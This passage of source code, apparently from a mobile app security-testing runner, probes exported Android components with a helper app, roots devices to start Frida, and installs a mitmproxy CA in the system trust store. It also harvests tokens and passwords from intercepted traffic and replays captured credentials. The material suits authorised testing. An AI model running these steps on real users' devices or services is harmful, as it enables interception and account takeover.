    // Clear any previous token result before launch. The helper may deliver the
    // exfil callback while `am start -W` is still waiting for the target screen.
    if (exfilToken) helperExfilStore.delete(exfilToken);
    const launchArgs = [
      "shell", "am", "start", "-W", "-n", `${metadata.package_name}/.ProbeActivity`,
    ];
    const launch = await adb(launchArgs, { timeoutMs: 60000, maxOutput: 20000 });
    commands.push({
      id: "helper-launch",
      argv: launchArgs,
      exit_code: launch.code,
      stdout: launch.stdout,
      stderr: launch.stderr,
      timed_out: launch.timedOut,
      duration_ms: launch.duration_ms,
    });
    let probe = null;
    let exfil = null;
    let logcatExcerpt = "";
    let probeAt = 0;
    const deadline = Date.now() + 45000;
    while (Date.now() < deadline) {
      if (exfilToken && !exfil) {
        const received = helperExfilStore.get(exfilToken);
        if (received) {
          exfil = received;
          helperExfilStore.delete(exfilToken);
          const exfilProbe = received.body?.probe;
          if (!probe && exfilProbe && typeof exfilProbe === "object") probe = exfilProbe;
        }
      }
      if (!probe) {
        const logcat = await adb(["logcat", "-d", "-t", "5000"], { timeoutMs: 30000, maxOutput: 1000000 }).catch(() => null);
        const lines = String(logcat?.stdout || "")
          .split(/\r?\n/)
          .filter((line) => line.includes("HELIOSCAN_PROBE_RESULT:"));
        if (lines.length) {
          const last = lines[lines.length - 1];
          const raw = last.slice(last.indexOf("HELIOSCAN_PROBE_RESULT:") + "HELIOSCAN_PROBE_RESULT:".length).trim();
          probe = parseProbeResult(raw);
          logcatExcerpt = lines.slice(-5).join("\n");
        }
      }
      if (probe && !probeAt) probeAt = Date.now();
      const pageReady = !attackerPageToken || attackerCollectorStore.has(attackerPageToken);
      if (probe && exfil && pageReady) break;
      if (probe && !exfil && Date.now() - probeAt > 4000 && pageReady) break;
      if (probe && exfil && !pageReady && Date.now() - probeAt > 15000) break;
      await sleep(500);
    }
    const baseStatus = helperProbeStatus(spec.operation, probe);
    let effect = null;
    if (spec.operation === "probe_service") {
      effect = serviceDataEffect(probe);
    } else if (spec.operation === "mission" && Array.isArray(probe?.steps)) {
      const serviceStep = probe.steps.find((step) => step?.operation === "probe_service" && serviceDataEffect(step.result));
      if (serviceStep) effect = serviceDataEffect(serviceStep.result);
      if (!effect && beforeState) {
        const afterState = await packageStateSnapshot(spec.target_package);
        effect = stateChangeEffect(beforeState, afterState);
      }
    } else if (beforeState && ["start_activity", "send_broadcast"].includes(spec.operation)) {
      const afterState = await packageStateSnapshot(spec.target_package);
      effect = stateChangeEffect(beforeState, afterState);
    }
    let status = baseStatus;
    let reason = helperProbeReason(spec.operation, probe, status);
    if ((spec.operation === "probe_service" || spec.operation === "bind_service") && status === "confirmed" && !effect) {
      const transactions = Array.isArray(probe?.transactions) ? probe.transactions : [];
      const rejected = transactions.filter((item) => item?.exception || item?.security_exception || item?.error).length;
      const descriptor = String(probe?.descriptor || "").trim();
      reason = `The helper APK (different package) bound to exported service ${spec.target_component || "component"}${descriptor ? ` and received the ${descriptor} Binder interface` : ""}. `
        + `${rejected ? `${rejected} malformed Binder transaction${rejected === 1 ? " was" : "s were"} rejected with framework exceptions; ` : ""}no application data was returned. Binding reachability is confirmed, not data exposure.`;
    }
    let uiTapConfirmed = false;
    if (spec.operation === "start_activity" && spec.observe_tap !== true) {
      await sleep(800);
      const uiDump = await adb(
        ["shell", "uiautomator dump --compressed /sdcard/helper_ui.xml >/dev/null; cat /sdcard/helper_ui.xml"],
        { timeoutMs: 20000, maxOutput: 60000 },
      ).catch(() => null);
      const uiXml = String(uiDump?.stdout || "");
      const uiOutput = uiXml.trim() ? condenseUiDumpOutput(uiXml) : "";
      if (uiOutput.trim()) {
        commands.push({
          id: "helper-observe-ui",
          argv: ["shell", "uiautomator dump --compressed /sdcard/helper_ui.xml"],
          exit_code: uiDump?.code ?? 0,
          stdout: truncate(uiOutput, MAX_OUTPUT),
          stderr: "",
          timed_out: false,
          duration_ms: uiDump?.duration_ms || 0,
        });
        effect = { type: "ui_output", label: "activity UI", excerpt: String(uiOutput).slice(0, 2000) };
        reason = `${reason} Captured UI: ${String(uiOutput).replace(/\s+/g, " ").slice(0, 400)}`;
      }
    }
    if (spec.observe_tap === true && spec.operation === "start_activity") {
      await sleep(700);
      const tapped = await tapActionButton();
      if (tapped) {
        const afterXml = String(tapped.after || "");
        const uiOutput = condenseUiDumpOutput(afterXml);
        commands.push({
          id: "helper-observe-tap",
          argv: ["shell", "input", "tap", String(tapped.x), String(tapped.y)],
          exit_code: 0,
          stdout: truncate(`Tapped ${JSON.stringify(tapped.label)} at ${tapped.x},${tapped.y}\n${afterXml}`, MAX_OUTPUT),
          stderr: "",
          timed_out: false,
          duration_ms: tapped.duration_ms || 0,
        });
        effect = { type: "ui_output", label: tapped.label, excerpt: String(uiOutput).slice(0, 2000) };
        if (/uid=\d+\([^)]*\)\s+gid=\d+\(/i.test(uiOutput)) {
          status = "confirmed";
          uiTapConfirmed = true;
          reason = "The helper APK (different package) launched the exported activity with the crafted extra; after a simulated victim tap the app displayed a shell identity (uid/gid).";
        } else {
          status = "inconclusive";
          reason = "The helper launched the exported activity and performed the simulated victim tap, but the app did not display the expected shell identity (uid/gid).";
        }
      } else {
        status = "inconclusive";
        reason = "The helper launched the exported activity, but no actionable button was visible for the simulated victim tap.";
      }
    }
    const dataBearing = spec.operation === "mission"
      ? (Array.isArray(probe?.steps) && probe.steps.some((step) => ["query_provider", "call_provider", "open_provider_file"].includes(step?.operation)
        || (step?.operation === "probe_service" && Boolean(serviceDataEffect(step.result)))))
      : (["query_provider", "call_provider", "open_provider_file"].includes(spec.operation)
        || (spec.operation === "probe_service" && Boolean(effect)));
    const capturedAppData = helperProbeHasTargetData(spec.operation, probe);
    const captureKind = capturedAppData
      ? "target_data"
      : effect?.type === "ui_output"
        ? "ui_output"
        : "probe_status";
    if (status === "confirmed" && !exfil) {
      if (dataBearing) {
        status = "inconclusive";
        reason = "The helper completed the probe but its exfil callback to HelioScan was not received; verify callback connectivity before confirming.";
      } else if (!uiTapConfirmed) {
        reason = `${reason} No exfil callback was received; this confirms cross-app reachability from the helper app, not data exfiltration.`;
      }
    } else if (status === "confirmed" && exfil && !uiTapConfirmed) {
      reason = capturedAppData
        ? `${reason} The helper callback delivered target-derived data to HelioScan.`
        : effect?.type === "ui_output"
          ? `${reason} The helper callback delivered the observed UI output to HelioScan.`
          : `${reason} HelioScan received the helper's probe-status callback; the payload contains no target data.`;
    }
    const helperBody = {
      status,
      reason,
      probe,
      exfil,
      effect,
      capture_kind: captureKind,
      captured_app_data: capturedAppData,
      helper: publicHelperMetadata(metadata),
      commands,
      device: state.serial,
      api_level: state.apiLevel,
      logcat_excerpt: [logcatExcerpt, exfil ? JSON.stringify(exfil.body) : ""].filter(Boolean).join("\n").slice(-6000),
      duration_ms: Date.now() - started,
    };
    sealHelperPayload(helperBody, helperEncryptionKey);
    return { status: 200, body: helperBody };
  } finally {
    if (installed) {
      await adb(["shell", "am", "force-stop", metadata.package_name], { timeoutMs: 15000 }).catch(() => {});
      await adb(["uninstall", metadata.package_name], { timeoutMs: 60000 }).catch(() => {});
    }
    if (installedTarget && payload.keep_target_installed !== true) {
      await adb(["shell", "am", "force-stop", installedTarget], { timeoutMs: 15000 }).catch(() => {});
      await adb(["uninstall", installedTarget], { timeoutMs: 60000 }).catch(() => {});
    }
    endRun();
  }
}

function backupPath(argv, reviewId) {
  const dir = path.join(DATA_DIR, "reviews", reviewId, "android-evidence");
  fs.mkdirSync(dir, { recursive: true });
  const index = argv.findIndex((item) => item === "-f" || item === "--file");
  if (index >= 0 && argv[index + 1]) {
    const raw = argv[index + 1];
    const resolved = path.resolve(dir, raw.includes("<EVIDENCE_DIR>") ? raw.replace("<EVIDENCE_DIR>", dir) : raw);
    if (!resolved.startsWith(path.join(DATA_DIR, "reviews", reviewId) + path.sep)) {
      throw new Error("Backup path must stay inside the review directory.");
    }
    argv[index + 1] = resolved;
    return resolved;
  }
  const file = path.join(dir, `backup-${Date.now()}.ab`);
  if (index >= 0) argv.splice(index + 1, 0, file);
  else argv.push("-f", file);
  return file;
}


function escapeRegExp(value) {
  return String(value).replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
}

function safeHost(url) {
  try {
    return new URL(String(url)).host;
  } catch {
    return "";
  }
}

async function fridaReachable() {
  // `frida-ps -U` can fail to enumerate processes on older Android images even
  // when frida-server is healthy. Treat the server process and its listening
  // port as the readiness signal; actual module execution remains the proof.
  const pid = await adb(["shell", "pidof", "frida-server"], { timeoutMs: 15000 }).catch(() => null);
  if (!pid || pid.code !== 0 || !String(pid.stdout || "").trim()) return false;
  const sockets = await adb(["shell", "cat", "/proc/net/tcp"], { timeoutMs: 15000 }).catch(() => null);
  return /69A2/i.test(String(sockets?.stdout || ""));
}

async function externalAdbRooted() {
  if (!state.external) return false;
  const identity = await adb(["shell", "id"], { timeoutMs: 15000 }).catch(() => null);
  return /uid=0/.test(String(identity?.stdout || ""));
}

async function ensureFrida() {
  if (state.fridaReady && await fridaReachable()) return true;
  state.fridaReady = false;
  if (String(process.env.ANDROID_DISABLE_ROOT || "") === "1") {
    state.fridaReason = "Root was disabled by ANDROID_DISABLE_ROOT=1. Frida/Objection and root-only storage paths are unavailable; command and proxy modules still run.";
    return false;
  }
  if (state.playstore) {
    state.fridaReason = "Play Store system images are production builds and cannot be rooted, so Frida and Objection are unavailable. Use the default emulator for instrumentation, or an external rooted test device.";
    return false;
  }
  if (state.external && !EXTERNAL_ALLOW_ROOT && !(await externalAdbRooted())) {
    state.fridaReason = "External device mode does not root the device. Frida and Objection are unavailable unless the device is already rooted (adb root) or ANDROID_EXTERNAL_ALLOW_ROOT=true is set for a disposable, rooted test device.";
    return false;
  }
  // The bundled frida-server cannot attach on this API 24 image (the agent
  // connection closes on spawn). Do not start and fail every module; report the
  // platform limitation once and let the Frida preflight skip those modules.
  if (Number(state.apiLevel) && Number(state.apiLevel) < 28) {
    state.fridaReason = `Frida runtime hooks require API 28 or newer on this runner. The current device is API ${state.apiLevel}; use an API 30+ emulator or an external rooted device.`;
    return false;
  }
  const abi = await adb(["shell", "getprop", "ro.product.cpu.abi"], { timeoutMs: 15000 }).catch(() => null);
  const is64 = /x86_64|arm64/i.test(String(abi?.stdout || ""));
  const modern = Number(state.apiLevel) >= 36;
  const fridaBinDir = modern ? "/opt/venv/bin" : "/opt/venv16/bin";
  const pathParts = String(process.env.PATH || "").split(":").filter((part) => part && part !== "/opt/venv/bin" && part !== "/opt/venv16/bin");
  process.env.PATH = [fridaBinDir, "/opt/venv/bin", ...pathParts].join(":");
  const server = modern
    ? (is64 ? FRIDA_SERVER_64 : FRIDA_SERVER_X86)
    : (is64 ? FRIDA_SERVER_64_16 : FRIDA_SERVER_X86_16);
  if (state.fridaServer !== server) {
    state.fridaReady = false;
    state.fridaServer = server;
  }
  const root = await adb(["root"], { timeoutMs: 20000 });
  const rootText = `${root.stdout || ""}\n${root.stderr || ""}`;
  if (/cannot run as root|production builds|not allowed|adbd cannot/i.test(rootText)) {
    state.fridaReason = state.playstore
      ? "Play Store system images are production builds and cannot be rooted."
      : "The device refused adb root, so Frida and Objection are unavailable.";
    log("adb root refused", rootText.trim().slice(0, 300));
    return false;
  }
  state.rooted = true;
  await sleep(2000);
  await adb(["wait-for-device"], { timeoutMs: 30000 });
  // adb root restarts adbd. Wait until the shell is actually root before
  // pushing and starting frida-server, otherwise the process runs as shell.
  for (let attempt = 0; attempt < 10; attempt += 1) {
    const id = await adb(["shell", "id"], { timeoutMs: 15000 }).catch(() => null);
    if (/uid=0\(root\)/.test(String(id?.stdout || ""))) break;
    await sleep(1000);
  }
  // A previous run may have left frida-server running as shell. Kill it so
  // the new root process can bind the Frida port.
  await adb(["shell", "killall", "frida-server"], { timeoutMs: 15000 }).catch(() => null);
  await sleep(1000);
  await adb(["push", server, "/data/local/tmp/frida-server"], { timeoutMs: 60000 });
  await adb(["shell", "chmod", "755", "/data/local/tmp/frida-server"], { timeoutMs: 15000 });
  const startCommands = [
    "nohup /data/local/tmp/frida-server >/dev/null 2>&1 &",
    "su -c '/data/local/tmp/frida-server >/dev/null 2>&1 &'",
    "setsid /data/local/tmp/frida-server >/dev/null 2>&1 &",
  ];
  for (const command of startCommands) {
    await adb(["shell", command], { timeoutMs: 15000 }).catch(() => null);
    // Be patient: frida-server may take tens of seconds to bind on a cold boot.
    for (let attempt = 0; attempt < 30; attempt += 1) {
      await sleep(2000);
      if (await fridaReachable()) {
        state.fridaReady = true;
        state.fridaReason = null;
        return true;
      }
    }
  }
  const check = await adb(["shell", "pidof", "frida-server"], { timeoutMs: 15000 });
  state.fridaReady = false;
  state.fridaReason = "frida-server could not be reached after start attempts. Frida and Objection modules are unavailable for this run.";
  log("frida-server did not start", String(root.stderr || "").slice(0, 200), String(check.stderr || "").slice(0, 200));
  return false;
}

async function startMitm() {
  if (state.mitm) return state.mitm;
  fs.mkdirSync(MITM_CONFDIR, { recursive: true });
  try { fs.rmSync(MITM_CAPTURE, { force: true }); } catch { /* ignore */ }
  const child = spawn("mitmdump", [
    "--set", `confdir=${MITM_CONFDIR}`,
    // The capstone uses a self-signed upstream. Without this, mitmproxy
    // returns 502 before the app-level pin can be evaluated.
    "--set", "ssl_insecure=true",
    "--listen-port", String(MITM_PORT),
    "--scripts", "/app/mitm-capture.py",
  ], {
    env: { ...process.env, MITM_CAPTURE_FILE: MITM_CAPTURE },
    stdio: ["ignore", "pipe", "pipe"],
  });
  state.mitm = child;
  child.stdout.on("data", (chunk) => log("[mitm]", String(chunk).trim().slice(0, 300)));
  child.stderr.on("data", (chunk) => log("[mitm:err]", String(chunk).trim().slice(0, 300)));
  child.on("error", (error) => {
    // A missing proxy binary is an environment failure; it must not become an
    // unhandled child-process error that kills the runner mid-suite.
    log("[mitm] failed to start", String(error?.message || error).slice(0, 300));
    if (state.mitm === child) state.mitm = null;
  });
  child.on("exit", () => { if (state.mitm === child) state.mitm = null; });
  for (let index = 0; index < 30; index += 1) {
    if (fs.existsSync(path.join(MITM_CONFDIR, "mitmproxy-ca-cert.pem"))) break;
    await sleep(500);
  }
  return child;
}

async function installCaFile(caPath, label = "CA") {
  if (state.playstore) {
    log(`system CA installation is unavailable on a Play Store image (${label})`);
    return { installed: false, reason: "System CA installation requires a rooted image; Play Store images are not rootable." };
  }
  if (state.external && !EXTERNAL_ALLOW_ROOT && !(await externalAdbRooted())) {
    log(`system CA installation is skipped on a non-rooted external device (${label})`);
    return { installed: false, reason: "System CA installation is skipped on a non-rooted external device." };
  }
  if (!caPath || !fs.existsSync(caPath)) {
    return { installed: false, reason: "The certificate file was not found." };
  }
  let pem = caPath;
  let probe = await run(["openssl", "x509", "-in", caPath, "-noout", "-subject", "-fingerprint", "-sha256"], { timeoutMs: 15000 });
  if (probe.code !== 0) {
    const converted = `${caPath}.pem`;
    const der = await run(["openssl", "x509", "-inform", "DER", "-in", caPath, "-out", converted], { timeoutMs: 15000 });
    if (der.code !== 0) {
      return { installed: false, reason: "The uploaded file is not a readable PEM or DER certificate." };
    }
    pem = converted;
    probe = await run(["openssl", "x509", "-in", pem, "-noout", "-subject", "-fingerprint", "-sha256"], { timeoutMs: 15000 });
    if (probe.code !== 0) {
      return { installed: false, reason: "The uploaded certificate could not be parsed." };
    }
  }
  const subject = (String(probe.stdout || "").match(/subject=\s*(.+)/i) || [])[1]?.trim() || label;
  const fingerprint = (String(probe.stdout || "").match(/SHA256 Fingerprint=\s*([0-9A-Fa-f:]+)/i) || [])[1] || null;
  const hash = await run(["openssl", "x509", "-in", pem, "-noout", "-subject_hash_old"], { timeoutMs: 15000 });
  const name = String(hash.stdout || "").split(/\r?\n/)[0].trim();
  if (!name) return { installed: false, subject, fingerprint, reason: "Could not compute the certificate hash." };
  await adb(["root"], { timeoutMs: 20000 });
  await sleep(1000);
  await adb(["wait-for-device"], { timeoutMs: 30000 });
  let installed = false;
  const remount = await adb(["remount"], { timeoutMs: 30000 });
  if (remount.code === 0) {
    const target = `/system/etc/security/cacerts/${name}.0`;
    const push = await adb(["push", pem, target], { timeoutMs: 30000 });
    if (push.code === 0) {
      await adb(["shell", "chmod", "644", target], { timeoutMs: 15000 });
      await adb(["shell", "chown", "root:root", target], { timeoutMs: 15000 });
      installed = true;
    }
  }
  if (!installed) {
    for (const dir of ["/data/misc/user/0/cacerts-added", "/data/misc/keychain/cacerts-added"]) {
      await adb(["shell", "mkdir", "-p", dir], { timeoutMs: 15000 });
      const target = `${dir}/${name}.0`;
      const push = await adb(["push", pem, target], { timeoutMs: 30000 });
      if (push.code === 0) {
        await adb(["shell", "chmod", "644", target], { timeoutMs: 15000 });
        await adb(["shell", "chown", "system:system", target], { timeoutMs: 15000 });
        installed = true;
      }
    }
  }
  return {
    installed,
    subject,
    fingerprint,
    name,
    reason: installed ? null : "The certificate could not be pushed to the trust store.",
  };
}

async function installMitmCa() {
  const ca = path.join(MITM_CONFDIR, "mitmproxy-ca-cert.pem");
  const result = await installCaFile(ca, "mitmproxy");
  return Boolean(result.installed);
}

async function setProxy(port) {
  const value = port ? `${MITM_HOST}:${port}` : ":0";
  await adb(["shell", "settings", "put", "global", "http_proxy", value], { timeoutMs: 15000 });
  // The lab API is cleartext on the Docker host. Forcing it through the
  // emulator proxy resets the stream before a response arrives, so search
  // and preview never leave "unexpected end of stream". The legacy
  // http_proxy key ignores the exclusion list, so disable it explicitly for
  // the UI probe phase and remove any modern proxy keys that could override it.
  const exclusions = port ? "localhost,127.0.0.1,::1,host.docker.internal" : "";
  await adb(["shell", "settings", "put", "global", "global_http_proxy_exclusion_list", exclusions], { timeoutMs: 15000 }).catch(() => null);
  for (const key of ["global_http_proxy_host", "global_http_proxy_port"]) {
    await adb(["shell", "settings", "delete", "global", key], { timeoutMs: 15000 }).catch(() => null);
  }
}

async function stopMitm() {
  if (state.mitm) {
    try { state.mitm.kill("SIGTERM"); } catch { /* ignore */ }
    await sleep(1000);
    try { state.mitm.kill("SIGKILL"); } catch { /* ignore */ }
    state.mitm = null;
  }
  await setProxy(null).catch(() => {});
}

function isMitmNoiseRecord(record) {
  const host = safeHost(record?.url).toLowerCase();
  if (!host) return false;
  if (MITM_NOISE_HOSTS.some((noise) => host === noise || host.endsWith(`.${noise}`))) return true;
  let pathname = "";
  try { pathname = new URL(String(record.url)).pathname; } catch { /* ignore */ }
  // Captive-portal and connectivity probes are generated by the OS, not the
  // app under test, even when they are plain HTTP.
  if (/(?:^|\/)(?:generate|gen)_204$/.test(pathname)) return true;
  if (host === "android.googleapis.com" && pathname === "/auth/devicekey") return true;
  return false;
}

function isMitmNoise(line) {
  try {
    return isMitmNoiseRecord(JSON.parse(line));
  } catch {
    return false;
  }
}

function readMitmCapture({ includeNoise = false } = {}) {
  try {
    return fs.readFileSync(MITM_CAPTURE, "utf8")
      .split(/\r?\n/)
      .filter(Boolean)
      .map((line) => {
        try { return JSON.parse(line); } catch { return null; }
      })
      .filter(Boolean)
      .filter((record) => includeNoise || !isMitmNoiseRecord(record));
  } catch {
    return [];
  }
}

let mitmCountCache = { at: 0, count: 0 };

function mitmCaptureCount() {
  if (Date.now() - mitmCountCache.at < 2000) return mitmCountCache.count;
  try {
    const count = readMitmCapture().length;
    mitmCountCache = { at: Date.now(), count };
    return count;
  } catch {
    mitmCountCache = { at: Date.now(), count: 0 };
    return 0;
  }
}

const NETWORK_SECRET_KEY_RE = /token|secret|key|password|passwd|pwd|credential|auth|session|cookie|jwt|admin|username|user|login|email|pin/i;
const NETWORK_HEADER_SECRET_RE = /authorization|cookie|x-api-key|x-auth|x-admin|token|secret|password|credential/i;
const NETWORK_PLACEHOLDER_RE = /^(?:null|none|true|false|<redacted>|\[redacted[^\]]*\]|—|-)$/i;

function networkSecretKind(key) {
  return String(key || "network-secret")
    .replace(/([a-z0-9])([A-Z])/g, "$1-$2")
    .toLowerCase()
    .replace(/[^a-z0-9]+/g, "-")
    .replace(/^-|-$/g, "") || "network-secret";
}

function addNetworkSecret(out, seen, key, value, record, location, path = null) {
  if (out.length >= 100) return;
  const text = String(value ?? "").trim();
  if (!text || text.length < 4 || text.length > 4000) return;
  if (NETWORK_PLACEHOLDER_RE.test(text)) return;
  const kind = networkSecretKind(key);
  const fingerprint = `${kind}:${text}`;
  if (seen.has(fingerprint)) return;
  seen.add(fingerprint);
  out.push({
    source: "android-network",
    kind,
    label: `${key} in ${location} ${record.method || ""} ${record.url || ""}`.trim(),
    value: text,
    fingerprint,
    metadata: {
      host: safeHost(record.url),
      location,
      path,
    },
  });
}

function collectJsonSecrets(value, pathParts, record, location, out, seen) {
  if (Array.isArray(value)) {
    value.forEach((item, index) => collectJsonSecrets(item, [...pathParts, index], record, location, out, seen));
    return;
  }
  if (!value || typeof value !== "object") return;
  for (const [key, item] of Object.entries(value)) {
    const nextPath = [...pathParts, key];
    if (NETWORK_SECRET_KEY_RE.test(key) && (typeof item === "string" || typeof item === "number")) {
      addNetworkSecret(out, seen, key, item, record, location, nextPath.join("."));
    }
    if (item && typeof item === "object") {
      collectJsonSecrets(item, nextPath, record, location, out, seen);
    }
  }
}

function extractBodySecrets(body, record, location, out, seen) {
  const text = String(body || "").trim();
  if (!text) return;
  if (/^[{[]/.test(text)) {
    try {
      collectJsonSecrets(JSON.parse(text), [], record, location, out, seen);
      return;
    } catch { /* fall through to form/plain parsing */ }
  }
  if (/^[A-Za-z_][A-Za-z0-9_.-]*=[^&]*(?:&|$)/.test(text)) {
    try {
      for (const [key, value] of new URLSearchParams(text)) {
        if (NETWORK_SECRET_KEY_RE.test(key)) addNetworkSecret(out, seen, key, value, record, location, key);
      }
      return;
    } catch { /* fall through */ }
  }
  for (const line of text.split(/\r?\n/)) {
    for (const match of line.matchAll(/([A-Za-z_][A-Za-z0-9_.-]*)\s*[:=]\s*["']?([^"'\s,;&}]+)/g)) {
      if (NETWORK_SECRET_KEY_RE.test(match[1])) addNetworkSecret(out, seen, match[1], match[2], record, location, match[1]);
    }
  }
}


const TRAFFIC_SECRET_HEADER = /^(?:authorization|proxy-authorization|cookie|set-cookie|x-api-key|x-auth-token)$/i;
const TRAFFIC_BODY_LIMIT = 8000;
const TRAFFIC_EXCHANGE_LIMIT = 50;

// Request/response evidence is useful after the runner container is gone, but
// it must not dump credentials or unbounded bodies into the review record.
function trafficHeaders(headers) {
  const source = headers && typeof headers === "object" ? headers : {};
  return Object.fromEntries(Object.entries(source).slice(0, 80).map(([name, value]) => [
    String(name).slice(0, 120),
    TRAFFIC_SECRET_HEADER.test(name)
      ? "<redacted>"
      : truncate(String(value ?? ""), 2000),
  ]));
}

function trafficBody(value) {
  return truncate(redactCommandOutput(String(value ?? "")), TRAFFIC_BODY_LIMIT);
}

function trafficUrl(value) {
  try {
    const url = new URL(String(value || ""));
    for (const key of url.searchParams.keys()) {
      if (/token|secret|password|passwd|api[_-]?key|session|cookie|auth/i.test(key)) {
        url.searchParams.set(key, "REDACTED");
      }
    }
    return url.href;
  } catch {
    return String(value || "");
  }
}

function trafficExchanges(records, moduleId) {
  return (Array.isArray(records) ? records : []).slice(0, TRAFFIC_EXCHANGE_LIMIT).map((record, index) => ({
    id: record.id || `${moduleId}-exchange-${index + 1}`,
    source: "android-network",
    captured_at: record.started_at || null,
    method: String(record.method || "GET").toUpperCase(),
    url: trafficUrl(record.url),
    status: record.status ?? null,
    error: record.error || null,
    request_headers: trafficHeaders(record.request_headers),
    request_body: trafficBody(record.request_body),
    response_headers: trafficHeaders(record.response_headers),
    response_body: trafficBody(record.response_body),
    request_bytes: String(record.request_body || "").length,
    response_bytes: String(record.response_body || "").length,
  }));
}

function formatNetworkTrafficLog(records) {
  const list = Array.isArray(records) ? records : [];
  if (!list.length) return "No HTTP or HTTPS requests were captured.";
  const lines = [`Captured ${list.length} request${list.length === 1 ? "" : "s"}:`];
  list.slice(0, 25).forEach((record, index) => {
    const method = String(record.method || "GET").toUpperCase();
    const url = trafficUrl(record.url);
    const status = record.error ? `ERROR ${record.error}` : `HTTP ${record.status ?? "—"}`;
    const flags = [];
    if (/^http:\/\//i.test(url)) flags.push("cleartext HTTP");
    const headers = trafficHeaders(record.request_headers);
    const auth = Object.keys(headers).filter((name) => /^(authorization|cookie|x-api-key)$/i.test(name));
    if (auth.length) flags.push(`${auth.join("/")} header captured`);
    const responseBytes = String(record.response_body || "").length;
    if (responseBytes) flags.push(`${responseBytes} B response`);
    lines.push(`${index + 1}. ${method} ${url} -> ${status}${flags.length ? ` · ${flags.join(" · ")}` : ""}`);
    const requestText = Object.entries(headers)
      .filter(([name]) => !/^(host|connection|accept-encoding|user-agent|keep-alive|content-length)$/i.test(name))
      .map(([name, value]) => `${name}: ${value}`)
      .join("; ");
    if (requestText) lines.push(`   Request headers: ${requestText}`);
    const requestBody = trafficBody(record.request_body);
    if (requestBody) lines.push(`   Request body: ${requestBody}`);
    const responseHeaders = trafficHeaders(record.response_headers);
    const responseText = Object.entries(responseHeaders)
      .filter(([name]) => !/^(date|connection|keep-alive|transfer-encoding|content-length)$/i.test(name))
      .map(([name, value]) => `${name}: ${value}`)
      .join("; ");
    if (responseText) lines.push(`   Response headers: ${responseText}`);
    const responseBody = trafficBody(record.response_body);
    if (responseBody) lines.push(`   Response body: ${responseBody}`);
  });
  return lines.join("\n");
}

function extractNetworkSecrets(records) {
  const out = [];
  const seen = new Set();
  for (const record of records) {
    for (const [header, value] of Object.entries(record.request_headers || {})) {
      if (NETWORK_HEADER_SECRET_RE.test(header) && String(value).length > 4) {
        addNetworkSecret(out, seen, header, value, record, "request header", header);
      }
    }
    for (const [header, value] of Object.entries(record.response_headers || {})) {
      if (NETWORK_HEADER_SECRET_RE.test(header) && String(value).length > 4) {
        addNetworkSecret(out, seen, header, value, record, "response header", header);
      }
    }
    extractBodySecrets(record.request_body, record, "request body", out, seen);
    extractBodySecrets(record.response_body, record, "response body", out, seen);
    const match = String(record.url || "").match(/[?&](token|access_token|api_key|apikey|secret|password|key)=([^&]+)/i);
    if (match) addNetworkSecret(out, seen, match[1], decodeURIComponent(match[2]), record, "URL parameter", match[1]);
  }
  return out;
}

function redactReplayBody(text, max = 500) {
  return String(text || "")
    .replace(/((?:access|refresh|id|session)?_?token|authorization|password|secret|api[_-]?key|set-cookie)\s*[:=]\s*["']?[^"'\s,&}]+/gi, "$1=<redacted>")
    .replace(/\s+/g, " ")
    .trim()
    .slice(0, max);
}

// Replay a captured authenticated read request from outside the app. If the
// same request without the captured credential is denied but succeeds with it,
// the captured value is a usable session credential, not just an interesting
// string in a log.
async function replayCapturedCredentials(records) {
  const impacts = [];
  const seen = new Set();
  for (const record of records) {
    if (impacts.length >= 5) break;
    const method = String(record.method || "").toUpperCase();
    if (!["GET", "HEAD"].includes(method)) continue;
    let url;
    try { url = new URL(String(record.url || "")); } catch { continue; }
    if (!["http:", "https:"].includes(url.protocol)) continue;
    const key = `${method} ${url.origin}${url.pathname}`;
    if (seen.has(key)) continue;
    const headers = record.request_headers || {};
    const credentialHeaders = Object.entries(headers)
      .filter(([name]) => /^(authorization|cookie|x-api-key)$/i.test(name) && String(headers[name] || "").length > 8);
    if (!credentialHeaders.length) continue;
    seen.add(key);
    const bareHeaders = Object.fromEntries(
      Object.entries(headers).filter(([name]) => !/^(authorization|cookie|x-api-key|host|content-length)$/i.test(name)),
    );
    const credentialMap = Object.fromEntries(credentialHeaders);
    try {
      const bare = await fetch(url, {
        method,
        headers: bareHeaders,
        redirect: "manual",
        signal: AbortSignal.timeout(8000),
      });
      const authenticated = await fetch(url, {
        method,
        headers: { ...bareHeaders, ...credentialMap },
        redirect: "manual",
        signal: AbortSignal.timeout(8000),
      });
      const denied = bare.status === 401 || bare.status === 403;
      const accepted = authenticated.status >= 200 && authenticated.status < 300;
      if (!denied || !accepted) continue;
      const body = method === "HEAD" ? "" : await authenticated.text();
      impacts.push({
        type: "credential_replay",
        method,
        url: `${url.origin}${url.pathname}`,
        headers_replayed: credentialHeaders.map(([name]) => name),
        unauthenticated_status: bare.status,
        authenticated_status: authenticated.status,
        response_excerpt: redactReplayBody(body),
        statement: `A credential (${credentialHeaders.map(([name]) => name).join("/")}) captured from the app was replayed against ${method} ${url.origin}${url.pathname} from outside the app: HTTP ${authenticated.status} with it and HTTP ${bare.status} without it.`,
      });
    } catch {
      /* The replay host may be unreachable from the runner; only a definitive
         status difference is reported. */
    }
  }
  return impacts;
}

function relativeActivityName(packageName, activity) {
  const text = String(activity || "").trim();
  const prefix = `${packageName}/`;
  return text.startsWith(prefix) ? text.slice(prefix.length) : text;
}

function launchArgv(packageName, launcherActivity) {
  const activity = relativeActivityName(packageName, launcherActivity);
  if (activity) return ["shell", "am", "start", "-n", `${packageName}/${activity}`];
  return ["shell", "monkey", "-p", packageName, "-c", "android.intent.category.LAUNCHER", "1"];
}

function launchCommandText(packageName, launcherActivity) {
  const argv = launchArgv(packageName, launcherActivity);
  if (argv[0] === "shell") return `adb shell ${argv.slice(1).join(" ")}`;
  return `adb ${argv.join(" ")}`;
}

async function launchApp(packageName, launcherActivity) {
  return adb(launchArgv(packageName, launcherActivity), { timeoutMs: 30000 });
}


async function installedPrimaryCpuAbi(packageName) {
  // `dumpsys package` is ~30 KB for one app; the default output cap truncates
  // it before primaryCpuAbi/extractNativeLibs, which made the ARM-extract
  // checks read empty values and silently skip the repair.
  const dump = await adb(["shell", "dumpsys", "package", packageName], { timeoutMs: 30000, maxOutput: 256 * 1024 }).catch(() => null);
  const text = String(dump?.stdout || "");
  return text.match(/\bprimaryCpuAbi=([^\s\r\n]+)/)?.[1] || "";
}

// Props can advertise a working ARM64 bridge while the linker still rejects
// ARM64 .so files loaded from a split. Launch once and use the crash buffer as
// the ground truth before running module probes.
async function arm64BridgeSmoke(packageName, nativeAbis = []) {
  if (!packageName) return null;
